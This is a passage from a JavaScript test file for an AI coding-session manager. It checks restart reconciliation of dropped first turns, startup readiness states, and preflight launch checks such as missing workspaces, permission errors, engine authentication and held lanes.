    it('pull-pointer carrier: a paste that genuinely SUCCEEDED despite a failed blocker-clear is not reported as dropped (PRR-B round 3)', () => {
      const { project, session } = live({ carrier: 'pointer' });
      store.activity.log({
        projectId: project.id, sessionId: session.id, eventType: sessions.POINTER_PASTE_OUTCOME_EVENT,
        detail: { engineId: 'claude', outcome: 'delivered', detail: null }
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 });
      assert.equal(store.activity.query({ sessionId: session.id, eventType: sessions.POINTER_PASTE_OUTCOME_EVENT }).length, 1,
        'untouched -- not duplicated');
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
    });

    it('a paste that was genuinely SKIPPED for an unrelated reason (not by this restart) also counts as resolved: no re-flag', () => {
      // "resolved" means ANY outcome on this watch's own channel, not only
      // 'delivered' -- a prior skip is just as much a real answer to "did
      // this watch's paste attempt conclude" as a success is.
      const { project, session } = live({ carrier: 'rules' });
      store.sessionRuleDeliveries.record({
        sessionId: session.id, projectId: project.id, engineId: 'claude',
        channel: 'prime-paste', outcome: 'skipped', skipReason: 'an unrelated withhold reason'
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 });
    });

    it('a paste genuinely resolved, but kickoffOwed is ALSO true: still flagged, for the kickoff -- no duplicate ledger write for the paste', () => {
      const { project, session } = live({ carrier: 'rules', kickoffOwed: true });
      store.sessionRuleDeliveries.record({
        sessionId: session.id, projectId: project.id, engineId: 'claude', channel: 'prime-paste', outcome: 'delivered'
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 }, 'the kickoff has no ledger to resolve against, so it is still taken at face value');
      assert.equal(store.sessionRuleDeliveries.listForSession(session.id).length, 1, 'the resolved paste row is not touched again');
      assert.equal(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }).length, 1);
    });

    it('a second restart does not re-flag even once the ledger already has an outcome from the first', () => {
      const { session } = live({ carrier: 'rules' });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 }, 'restart 1 writes the row');
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 },
        'restart 2: FIRST_TURN_DROPPED_ON_RESTART_EVENT already matches -- idempotency is keyed on THAT, not the ledger');
      assert.equal(store.sessionRuleDeliveries.listForSession(session.id).length, 1);
    });

    it('kickoffOwed alone (no paste owed at all -- a silent-prime launch with nothing to type): still recorded, with no ledger write', () => {
      const { session } = live({ carrier: 'rules', pasteOwed: false, kickoffOwed: true, deferred: true });
      // live() always writes a deliveryBase for carrier: 'rules'; a real
      // silent-prime launch would have pasteOwed: false regardless of which
      // base it carries, so the paste branch's own `pasteOwed &&` guard is
      // what is actually under test here, not the base's absence.
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 });
      assert.deepEqual(store.sessionRuleDeliveries.listForSession(session.id), [], 'no paste was owed -- nothing to write there');
      assert.equal(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }).length, 1);
    });

    it('a kickoff that genuinely SENT despite a failed blocker-clear is not reported as dropped (PRR-B round 4)', () => {
      // Same race as the paste's, for the kickoff: `injectCommand`
      // (`launchSend: true`) is withheld by the stored blocker exactly like
      // the paste is, so a blocker whose clear write threw can equally sit
      // beside a kickoff that genuinely sent -- recorded, durably, by
      // `launchKickoff.kickoff()`'s own `'launch.kickoff'` activity entry.
      const { session } = live({ carrier: 'rules', pasteOwed: false, kickoffOwed: true });
      store.activity.log({
        projectId: store.sessions.get(session.id).projectId, sessionId: session.id,
        eventType: 'launch.kickoff', detail: { observed: 'sent' }
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 });
      assert.equal(store.activity.query({ sessionId: session.id, eventType: 'launch.kickoff' }).length, 1, 'untouched -- not duplicated');
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
    });

    it('a kickoff genuinely sent, but the PASTE is still owed and unresolved: still flagged, for the paste -- the kickoff receipt is not touched', () => {
      const { project, session } = live({ carrier: 'rules', pasteOwed: true, kickoffOwed: true });
      store.activity.log({
        projectId: project.id, sessionId: session.id, eventType: 'launch.kickoff', detail: { observed: 'sent' }
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 }, 'the paste has no resolution yet, so it is still owed');
      assert.equal(store.sessionRuleDeliveries.listForSession(session.id).length, 1);
      assert.equal(store.sessionRuleDeliveries.listForSession(session.id)[0].channel, 'prime-paste');
      assert.equal(store.activity.query({ sessionId: session.id, eventType: 'launch.kickoff' }).length, 1, 'the kickoff receipt is not touched');
    });

    it('both channels genuinely resolved despite the stored blocker never clearing: not flagged at all', () => {
      const { project, session } = live({ carrier: 'rules', pasteOwed: true, kickoffOwed: true });
      store.sessionRuleDeliveries.record({
        sessionId: session.id, projectId: project.id, engineId: 'claude', channel: 'prime-paste', outcome: 'delivered'
      });
      store.activity.log({
        projectId: project.id, sessionId: session.id, eventType: 'launch.kickoff', detail: { observed: 'sent' }
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 });
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
    });

    it('neither pasteOwed nor kickoffOwed (an older marker shape, or a launch that owed neither): not flagged', () => {
      const { session } = live({ carrier: 'rules', pasteOwed: false, kickoffOwed: false });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 });
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
    });

    // Addendum A483-R5: `0` server.js edits -- GET /api/sessions/:project/status
    // already returns whatever getSessionStatus returns, so adding
    // firstTurnDroppedOnRestart here is the whole visibility fix, covering all
    // four launch shapes (unlike GET /api/launch-sequences's rulesRow, which
    // only reaches two of them -- see test/api-launch-sequences.test.js).
    for (const shape of [
      { label: 'with-rules', carrier: 'rules', pasteOwed: true, kickoffOwed: false },
      { label: 'no-rules', carrier: 'rules', pasteOwed: false, kickoffOwed: true },
      { label: 'silent-prime', carrier: 'rules', pasteOwed: false, kickoffOwed: true },
      { label: 'pull-pointer', carrier: 'pointer', pasteOwed: true, kickoffOwed: false }
    ]) {
      it(`getSessionStatus surfaces firstTurnDroppedOnRestart beside launchBlocker for a ${shape.label} launch (#2193, Addendum A483-R5)`, () => {
        const { project, session } = live({ carrier: shape.carrier, pasteOwed: shape.pasteOwed, kickoffOwed: shape.kickoffOwed });
        const blockerBefore = store.sessions.get(session.id).launchBlocker;
        // Read via the activity log directly, not getSessionStatus, before
        // reconciling: getSessionStatus itself reads the live pane
        // (mocked AT_PROMPT in this describe) and would clear the blocker
        // first, which is the very thing under test, not a setup step.
        assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), [],
          'nothing recorded yet');
        assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 });
        const status = sessions.getSessionStatus(project.name);
        assert.ok(status.firstTurnDroppedOnRestart, 'present once the restart is confirmed to have dropped it');
        assert.equal(status.firstTurnDroppedOnRestart.code, blockerBefore.code);
        assert.equal(status.firstTurnDroppedOnRestart.engineId, 'claude');
        assert.equal(status.firstTurnDroppedOnRestart.observedAt, blockerBefore.observedAt, 'ties back to the exact blocker occurrence');
      });
    }

    it('getSessionStatus reads null for a session nothing has flagged', () => {
      const { project } = live({ deferred: false });
      assert.equal(sessions.getSessionStatus(project.name).firstTurnDroppedOnRestart, null);
    });

    it('a REAL no-rules ordinary launch (an eager unrelated row already exists): the drop is still recorded, and that row is preserved untouched (PRR-B C2 round 2)', () => {
      // _runEngineInit writes this row EAGERLY, before _deferEngineInit's
      // watch even starts, for every no-rules project (lib/sessions.js ~990) --
      // a true, complete, unrelated fact this function must never touch.
      const { project, session } = live({ carrier: 'rules' });
      store.sessionRuleDeliveries.record({
        sessionId: session.id, projectId: project.id, engineId: 'claude', channel: 'none', outcome: 'no-rules'
      });
      const eagerRowBefore = store.sessionRuleDeliveries.listForSession(session.id)[0];
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 },
        'a bare row-count guard would have skipped this -- the eager row must not blind it');
      const rows = store.sessionRuleDeliveries.listForSession(session.id);
      assert.equal(rows.length, 2, 'the eager row is preserved, not overwritten -- a SECOND row is added');
      assert.deepEqual(rows[0], eagerRowBefore, 'untouched');
      assert.equal(rows[1].channel, 'prime-paste');
      assert.equal(rows[1].outcome, 'skipped');
      assert.match(rows[1].skipReason, /restarted/);
      assert.equal(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }).length, 1,
        'the forensic trail fires even though the carrier ledger already had an unrelated row');
      // Acknowledged, not fixed here: GET /api/launch-sequences's `rulesRow`
      // still takes `[0]` (oldest), so the panel's `rulesDelivery` field
      // keeps showing the OLD, unrelated row for this launch, not the drop
      // just recorded -- `rows[0]` above is exactly what that field would
      // read. Closing this needs a one-line server.js change (prefer the
      // newest `prime-paste` row); out of this car's file scope, proposed to
      // PM/Arc rather than made here.
      assert.notEqual(rows[0].channel, 'prime-paste', 'documents the exact row the panel still shows for this launch shape');
    });

    it('a REAL silent-prime ordinary launch (an eager rules-hook row already exists): the drop is still recorded, and that row is preserved untouched (PRR-B C2 round 2)', () => {
      const { project, session } = live({ carrier: 'rules' });
      store.sessionRuleDeliveries.record({
        sessionId: session.id, projectId: project.id, engineId: 'claude', channel: 'rules-hook', outcome: 'written', ruleIds: [1], digest: 'abc'
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 });
      const rows = store.sessionRuleDeliveries.listForSession(session.id);
      assert.equal(rows.length, 2);
      assert.equal(rows[0].channel, 'rules-hook', 'untouched');
      assert.equal(rows[0].outcome, 'written', 'untouched -- a separate concern (#1063\'s receipt) this function must not disturb');
      assert.equal(rows[1].channel, 'prime-paste');
      assert.equal(rows[1].outcome, 'skipped');
    });

    it('a session with no stored blocker is not flagged at start', () => {
      const { session } = live({ blocker: false });
      sessions.startLaunchBlockerSweep();
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
    });

    it('a later, unrelated dialog with no matching deferral marker is not flagged (PRR-B C1: already-delivered case)', () => {
      // Models a session whose first turn delivered fine, long ago, and whose
      // admission gate (`_refuseAtStartupDialog`) later set a brand new
      // blocker for a dialog that reappeared well after — `deferred: false`
      // stores the blocker with no FIRST_TURN_DEFERRED_EVENT marker beside it,
      // exactly as that path does (it goes through `_reconcileLaunchBlocker`,
      // never `_deferEngineInit`'s `onDialog`).
      const { session } = live({ deferred: false });
      sessions.startLaunchBlockerSweep();
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
      assert.deepEqual(store.sessionRuleDeliveries.listForSession(session.id), [], 'no ledger row either -- nothing was owed');
      // The blocker itself is untouched either way: this function only ever reads it.
      assert.equal(store.sessions.get(session.id).launchBlocker.code, 'trust_required');
    });

    it('a second start, already running, does not re-flag', () => {
      const { session } = live();
      sessions.startLaunchBlockerSweep();
      sessions.startLaunchBlockerSweep();
      assert.equal(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }).length, 1);
    });

    it('a dialog still standing across several restarts (before it is ever answered) is recorded once, not once per restart', () => {
      const { session } = live();
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 }, 'restart 1');
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 }, 'restart 2: the ledger row from restart 1 already answers "owed?"');
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 }, 'restart 3');
      assert.equal(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }).length, 1);
      assert.equal(store.sessionRuleDeliveries.listForSession(session.id).length, 1);
    });

    it('reconcileDeferredFirstTurnsOnRestart is callable directly and counts what it flagged', () => {
      const { session: a } = live();
      const { session: b } = live();
      live({ blocker: false });
      live({ deferred: false });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 2 });
      for (const session of [a, b]) {
        assert.equal(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }).length, 1);
      }
    });

    it('one project that cannot be checked is logged, and the next is still flagged', () => {
      const broken = live();
      const fine = live();
      const realGetActive = store.sessions.getActive;
      store.sessions.getActive = (projectId) => {
        if (projectId === broken.project.id) throw new Error('store exploded');
        return realGetActive(projectId);
      };
      let out = '';
      setConsoleStream({ write: (chunk) => { out += chunk; } });
      setLevel('warn');
      try {
        assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 1 });
      } finally {
        setLevel('error');
        setConsoleStream(null);
        store.sessions.getActive = realGetActive;
      }
      assert.match(out, /Could not record a restart-dropped first turn/);
      assert.match(out, /store exploded/);
      assert.equal(store.activity.query({ sessionId: fine.session.id, eventType: 'launch.first_turn_dropped_on_restart' }).length, 1);
      assert.deepEqual(store.activity.query({ sessionId: broken.session.id, eventType: 'launch.first_turn_dropped_on_restart' }), []);
    });

    it('the same, with the dialog still up after the restart: the first tick keeps it', () => {
      const { session } = live();
      startupDialog.look = (name) => { looks.push(name); return AT_DIALOG; };
      sessions.startLaunchBlockerSweep();
      armed[0].fn();
      assert.equal(store.sessions.get(session.id).launchBlocker.code, 'trust_required');
      assert.equal(crashCause(session.id), 'trust_required');
    });
  });

  describe('startupReadiness (#2953)', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    /**
     * A minimal launch-sequence row, as `store.launchSequences.getBySession`
     * would shape one. `sessionId: null` keeps this a pure unit test of
     * `startupReadiness`'s own branching: with no session id, the model-
     * admission check it runs first (#2188) short-circuits to null, which is
     * unrelated to the bug this describe block covers.
     * @param {object} [over] - Fields to override
     * @returns {object}
     */
    function seq(over = {}) {
      return {
        id: 1, sessionId: null, revision: 1, applicability: 'applicable', cursor: 3,
        recovery: 'none', recoveryMode: null, recoveryClearedAt: null,
        unreadyAt: null, readyAt: null, preflight: null,
        ...over
      };
    }

    it('reads "ready" once a sequence has attested READY, even though the 2-minute observation window stamped it unready first', () => {
      const out = sessions.startupReadiness(seq({ unreadyAt: '2026-11-09 00:56:00', readyAt: '2026-11-09 00:58:10' }));
      assert.equal(out.state, 'ready');
      assert.equal(out.blocker, null);
      assert.equal(out.readyAt, '2026-11-09 00:58:10');
    });

    it('still reads "needs-attention"/"unready" when the window fired and READY was never attested', () => {
      const out = sessions.startupReadiness(seq({ unreadyAt: '2026-11-09 00:56:00' }));
      assert.equal(out.state, 'needs-attention');
      assert.equal(out.blocker, 'unready');
      assert.equal(out.step, `Starting — step 4 of ${store.LAUNCH_STEP_IDS.length}`);
    });

    it('reads "starting" with neither readyAt nor unreadyAt set', () => {
      const out = sessions.startupReadiness(seq());
      assert.equal(out.state, 'starting');
      assert.equal(out.blocker, null);
    });

    it('a withheld recovery task step still wins over a stamped READY (defensive: recovery/damaged-handoff are checked before readyAt)', () => {
      const out = sessions.startupReadiness(seq({
        recovery: 'required', recoveryMode: 'strict', cursor: 3, readyAt: '2026-11-09 00:58:10', unreadyAt: '2026-11-09 00:56:00'
      }));
      assert.equal(out.state, 'needs-attention');
      assert.equal(out.blocker, 'recovery-required');
    });

    it('a not-applicable sequence with no damaged handoff reads "ready" regardless of a stamped unreadyAt', () => {
      const out = sessions.startupReadiness(seq({ applicability: 'not-applicable', unreadyAt: '2026-11-09 00:56:00' }));
      assert.equal(out.state, 'ready');
    });
  });

  describe('preflightSessionLaunch (#3202)', () => {
    let sessions;
    let tmux;
    let wrapRunRegistry;
    let controlGate;
    let enginesModule;
    let origDetectEngine;
    let projDir;
    let projectsDir;

    before(() => {
      sessions = require('../lib/sessions');
      tmux = require('../lib/tmux');
      wrapRunRegistry = require('../lib/wrap-run-registry');
      controlGate = require('../lib/control-gate');
      enginesModule = require('../lib/engines');
      // Ubuntu CI (GitHub Actions check run 137499825988): ubuntu-latest
      // runners have no real `claude`/`codex` CLI on PATH, so every test
      // below that uses engine: 'claude' and means to exercise a LATER
      // check hit ENGINE_BINARY_MISSING instead on that runner, never
      // reaching the condition each test actually names. Stubbed for the
      // whole block; the two tests that specifically target
      // ENGINE_BINARY_MISSING use a nonexistent engine id instead, which
      // fails earlier (no resolvable profile) and never reaches this stub.
      origDetectEngine = enginesModule.detectEngine;
      enginesModule.detectEngine = () => ({ available: true, path: '/fake/bin/engine' });
      // #3202's own describe sits after `describe('sessions', ...)` has
      // already closed, so its `projectsDir` local is out of scope — the
      // STORE it configured is still live (a file-scoped singleton), and
      // `store._getBasePath()` is the same value that outer block's own
      // `tmpDir` was, so this resolves the identical directory.
      projectsDir = path.join(store._getBasePath(), 'projects');

      projDir = path.join(projectsDir, 'preflight-test');
      fs.mkdirSync(projDir, { recursive: true });
      store.projects.create({ name: 'preflight-test', path: projDir, engine: 'claude' });
    });

    after(() => {
      enginesModule.detectEngine = origDetectEngine;
    });

    it('the healthy project reads ok:true with every check recorded', () => {
      const result = sessions.preflightSessionLaunch('preflight-test');
      assert.equal(result.ok, true);
      assert.equal(result.project, 'preflight-test');
      assert.equal(result.code, null);
      assert.equal(result.category, null);
      assert.equal(result.canEditProperties, false);
      assert.ok(result.checks.length > 0);
      assert.ok(result.checks.every((c) => c.ok === true), `expected every check to pass: ${JSON.stringify(result.checks)}`);
    });

    it('workspace_missing / WORKSPACE_MISSING: project not registered', () => {
      const result = sessions.preflightSessionLaunch('no-such-project-exists');
      assert.equal(result.ok, false);
      assert.equal(result.code, 'WORKSPACE_MISSING');
      assert.equal(result.category, 'workspace_missing');
      assert.equal(result.canEditProperties, true);
      assert.ok(result.remediation);
    });

    it('workspace_missing / WORKSPACE_MISSING: configured path does not exist on disk', () => {
      const missingDir = path.join(projectsDir, 'preflight-missing-path');
      store.projects.create({ name: 'preflight-missing-path', path: missingDir, engine: 'claude' });
      const result = sessions.preflightSessionLaunch('preflight-missing-path');
      assert.equal(result.ok, false);
      assert.equal(result.code, 'WORKSPACE_MISSING');
      assert.equal(result.category, 'workspace_missing');
    });

    it('workspace_missing / WORKSPACE_MISSING: configured path is a file, not a directory', () => {
      const filePath = path.join(projectsDir, 'preflight-not-a-dir.txt');
      fs.writeFileSync(filePath, 'not a directory');
      store.projects.create({ name: 'preflight-not-a-dir', path: filePath, engine: 'claude' });
      const result = sessions.preflightSessionLaunch('preflight-not-a-dir');
      assert.equal(result.ok, false);
      assert.equal(result.code, 'WORKSPACE_MISSING');
    });

    it('filesystem_permission_denied / TCC_PERMISSION_DENIED: an unreadable workspace directory', () => {
      // A real EACCES from chmod 0 — the same shape this check exists to
      // catch (an `ls` that is refused, not one that hangs), reached without
      // needing a real TCC-protected macOS directory. Skipped under root,
      // where chmod 0 does not actually block the owner from reading.
      if (process.getuid && process.getuid() === 0) return;
      const blockedDir = path.join(projectsDir, 'preflight-blocked');
      fs.mkdirSync(blockedDir, { recursive: true });
      store.projects.create({ name: 'preflight-blocked', path: blockedDir, engine: 'claude' });
      fs.chmodSync(blockedDir, 0o000);
      try {
        const result = sessions.preflightSessionLaunch('preflight-blocked');
        assert.equal(result.ok, false);
        assert.equal(result.code, 'TCC_PERMISSION_DENIED');
        assert.equal(result.category, 'filesystem_permission_denied');
        assert.ok(result.retryable);
      } finally {
        fs.chmodSync(blockedDir, 0o755);
      }
    });

    it('engine_binary_missing / ENGINE_BINARY_MISSING: the configured engine has no resolvable profile', () => {
      const dir = path.join(projectsDir, 'preflight-bad-engine');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-bad-engine', path: dir, engine: 'claude' });
      const result = sessions.preflightSessionLaunch('preflight-bad-engine', { engineOverride: 'no-such-engine-at-all' });
      assert.equal(result.ok, false);
      assert.equal(result.code, 'ENGINE_BINARY_MISSING');
      assert.equal(result.category, 'engine_binary_missing');
    });

    it('engine_auth_or_config_invalid / ENGINE_AUTH_REQUIRED: the injected probeEngineAuth seam reports explicitly unauthenticated', () => {
      const dir = path.join(projectsDir, 'preflight-not-authed');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-not-authed', path: dir, engine: 'claude' });
      const result = sessions.preflightSessionLaunch('preflight-not-authed', {
        probeEngineAuth: () => ({ authenticated: false, reason: 'Not logged in' })
      });
      assert.equal(result.ok, false);
      assert.equal(result.code, 'ENGINE_AUTH_REQUIRED');
      assert.equal(result.category, 'engine_auth_or_config_invalid');
      assert.ok(result.retryable);
      assert.match(result.message, /Not logged in/);
    });

    it('engine_auth_or_config_invalid: ENGINE_AUTH_REQUIRED and ENGINE_CONFIG_INVALID are distinct codes under the same category', () => {
      const dir = path.join(projectsDir, 'preflight-authed-but-bad-config');
      fs.mkdirSync(path.join(dir, '.tangleclaw'), { recursive: true });
      fs.writeFileSync(path.join(dir, '.tangleclaw', 'project.json'), '{ not valid json');
      store.projects.create({ name: 'preflight-authed-but-bad-config', path: dir, engine: 'claude' });
      // Explicitly authenticated (never the default — proves the auth
      // check genuinely ran and passed, not merely that it was skipped).
      const result = sessions.preflightSessionLaunch('preflight-authed-but-bad-config', {
        probeEngineAuth: () => ({ authenticated: true })
      });
      assert.equal(result.ok, false);
      assert.equal(result.code, 'ENGINE_CONFIG_INVALID');
      assert.notEqual(result.code, 'ENGINE_AUTH_REQUIRED');
    });

    it('_defaultProbeEngineAuth has no known probe for a non-Codex engine: always authenticated:true', () => {
      assert.deepEqual(sessions._defaultProbeEngineAuth({}, 'claude'), { authenticated: true });
    });

    it('_defaultProbeEngineAuth: fail-safe on an absent binary, a timeout, or unrecognized output — never flags unauthenticated', () => {
      assert.deepEqual(
        sessions._defaultProbeEngineAuth({}, 'codex', { spawnSyncFn: () => ({ error: new Error('ENOENT') }) }),
        { authenticated: true }, 'a genuinely missing codex CLI (the real Linux CI shape) must read as unknown, not unauthenticated'
      );
      assert.deepEqual(
        sessions._defaultProbeEngineAuth({}, 'codex', { spawnSyncFn: () => { throw new Error('spawn failed'); } }),
        { authenticated: true }, 'a spawn that throws outright must also read as unknown'
      );
      assert.deepEqual(
        sessions._defaultProbeEngineAuth({}, 'codex', { spawnSyncFn: () => ({ status: 0, stdout: 'something unrelated', stderr: '' }) }),
        { authenticated: true }, 'output matching neither pattern must never be guessed as unauthenticated'
      );
    });

    it('_defaultProbeEngineAuth: matches an explicit "not logged in" verdict on STDERR specifically — the real codex-preflight.js bug this avoids', () => {
      // Confirmed empirically (escalated, ruled on): `codex login status`'s
      // human-readable verdict prints to stderr, not stdout — the exact
      // reason `codexPreflight.readCodexAuthMode` (stdout only) could not
      // be reused as-is. stdout empty, stderr carrying the real verdict,
      // mirrors the shape a real `codex login status` actually produces.
      const result = sessions._defaultProbeEngineAuth({}, 'codex', {
        spawnSyncFn: () => ({ status: 0, stdout: '', stderr: 'Not logged in\n' })
      });
      assert.equal(result.authenticated, false);
      assert.match(result.reason, /Not logged in/);
    });

    it('_defaultProbeEngineAuth: a real, logged-in verdict ("Logged in using ChatGPT") never false-positives as unauthenticated', () => {
      const result = sessions._defaultProbeEngineAuth({}, 'codex', {
        spawnSyncFn: () => ({ status: 0, stdout: '', stderr: 'Logged in using ChatGPT\n' })
      });
      assert.equal(result.authenticated, true);
    });

    it('engine_auth_or_config_invalid / ENGINE_CONFIG_INVALID: malformed .tangleclaw/project.json', () => {
      const dir = path.join(projectsDir, 'preflight-malformed-config');
      fs.mkdirSync(path.join(dir, '.tangleclaw'), { recursive: true });
      fs.writeFileSync(path.join(dir, '.tangleclaw', 'project.json'), '{ not valid json');
      store.projects.create({ name: 'preflight-malformed-config', path: dir, engine: 'claude' });
      const result = sessions.preflightSessionLaunch('preflight-malformed-config');
      assert.equal(result.ok, false);
      assert.equal(result.code, 'ENGINE_CONFIG_INVALID');
      assert.equal(result.category, 'engine_auth_or_config_invalid');
    });

    it('engine_auth_or_config_invalid / ENGINE_CONFIG_INVALID: an unconfirmable selected model', () => {
      const dir = path.join(projectsDir, 'preflight-bad-model');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-bad-model', path: dir, engine: 'claude' });
      store.projectConfig.save(dir, { model: 'definitely-not-a-real-model-id' });
      const result = sessions.preflightSessionLaunch('preflight-bad-model');
      assert.equal(result.ok, false);
      assert.equal(result.code, 'ENGINE_CONFIG_INVALID');
      assert.equal(result.category, 'engine_auth_or_config_invalid');
    });

    it('engine_auth_or_config_invalid / ENGINE_CONFIG_INVALID: a retired model names its replacement, never auto-remapped (#3440 MODEL_RETIRED)', () => {
      const dir = path.join(projectsDir, 'preflight-retired-model');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-retired-model', path: dir, engine: 'antigravity' });
      store.projectConfig.save(dir, { model: 'argon' });
      const result = sessions.preflightSessionLaunch('preflight-retired-model');
      assert.equal(result.ok, false);
      assert.equal(result.code, 'ENGINE_CONFIG_INVALID');
      assert.equal(result.category, 'engine_auth_or_config_invalid');
      const check = result.checks.find((c) => c.id === 'model_confirmed');
      assert.equal(check.code, 'MODEL_RETIRED');
      assert.match(check.detail, /gemini-4-neon-high/);
      assert.match(result.message, /retired/);
      assert.match(result.message, /gemini-4-neon-high/);
    });

    it('launch_blocked_or_timeout / LAUNCH_BLOCKED: the lane is HELD', () => {
      const orig = controlGate.checkMutation;
      controlGate.checkMutation = () => ({ status: 423, code: 'CONTROL_HELD', message: 'this lane is on HOLD: test', details: {} });
      try {
        const result = sessions.preflightSessionLaunch('preflight-test');
        assert.equal(result.ok, false);
        assert.equal(result.code, 'LAUNCH_BLOCKED');
        assert.equal(result.category, 'launch_blocked_or_timeout');
      } finally {
        controlGate.checkMutation = orig;
      }
    });

    it('launch_blocked_or_timeout / LAUNCH_BLOCKED: the lane is STOPPED', () => {
      const orig = controlGate.checkMutation;
      controlGate.checkMutation = () => ({ status: 423, code: 'CONTROL_STOPPED', message: 'this lane is STOPPED: test', details: {} });
      try {
        const result = sessions.preflightSessionLaunch('preflight-test');
        assert.equal(result.ok, false);
        assert.equal(result.code, 'LAUNCH_BLOCKED');
      } finally {
        controlGate.checkMutation = orig;
      }
    });

    it('launch_blocked_or_timeout / LAUNCH_BLOCKED: a governed wrap is running', () => {
      const orig = wrapRunRegistry.get;
      wrapRunRegistry.get = () => ({ running: true, stale: false });
      try {
        const result = sessions.preflightSessionLaunch('preflight-test');
        assert.equal(result.ok, false);
        assert.equal(result.code, 'LAUNCH_BLOCKED');
        assert.equal(result.category, 'launch_blocked_or_timeout');
        assert.ok(result.retryable);
      } finally {
        wrapRunRegistry.get = orig;
      }
    });

    it('launch_blocked_or_timeout / LAUNCH_TIMEOUT: an existing session whose tmux probe never answers', () => {
      const dir = path.join(projectsDir, 'preflight-wedged');
      fs.mkdirSync(dir, { recursive: true });
      const project = store.projects.create({ name: 'preflight-wedged', path: dir, engine: 'claude' });
      const session = store.sessions.start({ projectId: project.id, engineId: 'claude', tmuxSession: 'preflight-wedged-tmux' });
      const origProbe = tmux.probeSession;
      tmux.probeSession = () => ({ answered: false, live: false, cause: 'read-timed-out' });
      try {
        const result = sessions.preflightSessionLaunch('preflight-wedged');
        assert.equal(result.ok, false);
        assert.equal(result.code, 'LAUNCH_TIMEOUT');
        assert.equal(result.category, 'launch_blocked_or_timeout');
        assert.ok(result.retryable);
      } finally {
        tmux.probeSession = origProbe;
        store.sessions.markCrashed(session.id, 'test cleanup');
      }
    });

    describe('workspace readable by THIS process vs. by the tmux server that will actually host it (PRR-A R1 BLOCKING 1)', () => {
      let origHomedir;
      let n = 0;

      // A real, genuinely-readable directory (the first check,
      // _probeWorkspaceReadable, must pass) that ALSO resolves as "under a
      // TCC-protected root" once os.homedir() is stubbed to treat
      // projectsDir's parent as home — the exact split BLOCKING 1 is
      // about: readable by this node process, but that says nothing about
      // the tmux server that actually launches. Each call makes its own
      // fresh name/path: nothing here is shared across tests.
      function freshProtectedProject() {
        n += 1;
        const name = `blocking1-${n}-${Date.now()}`;
        const dir = path.join(projectsDir, 'Documents', name);
        fs.mkdirSync(dir, { recursive: true });
        store.projects.create({ name, path: dir, engine: 'claude' });
        return name;
      }

      beforeEach(() => {
        origHomedir = os.homedir;
        os.homedir = () => projectsDir;
      });

      afterEach(() => {
        os.homedir = origHomedir;
      });

      it('reads ok:true when the TCC-authorized server itself reports readable', () => {
        const origHealth = tmux.probeTccServerHealth;
        tmux.probeTccServerHealth = () => ({ socket: 'x', running: true, anchorAlive: true, readable: true });
        try {
          const name = freshProtectedProject();
          const result = sessions.preflightSessionLaunch(name);
          assert.equal(result.ok, true);
        } finally {
          tmux.probeTccServerHealth = origHealth;
        }
      });

      it('falls back to ok:true when the TCC-authorized server cannot read it but the default server can (#3148)', () => {
        const origHealth = tmux.probeTccServerHealth;
        const origReadable = tmux.probeTccReadable;
        tmux.probeTccServerHealth = () => ({ socket: 'x', running: false, anchorAlive: false, readable: null });
        tmux.probeTccReadable = (cwd, opts) => !opts || !opts.socket; // default server (no socket arg) reads fine
        try {
          const name = freshProtectedProject();
          const result = sessions.preflightSessionLaunch(name);
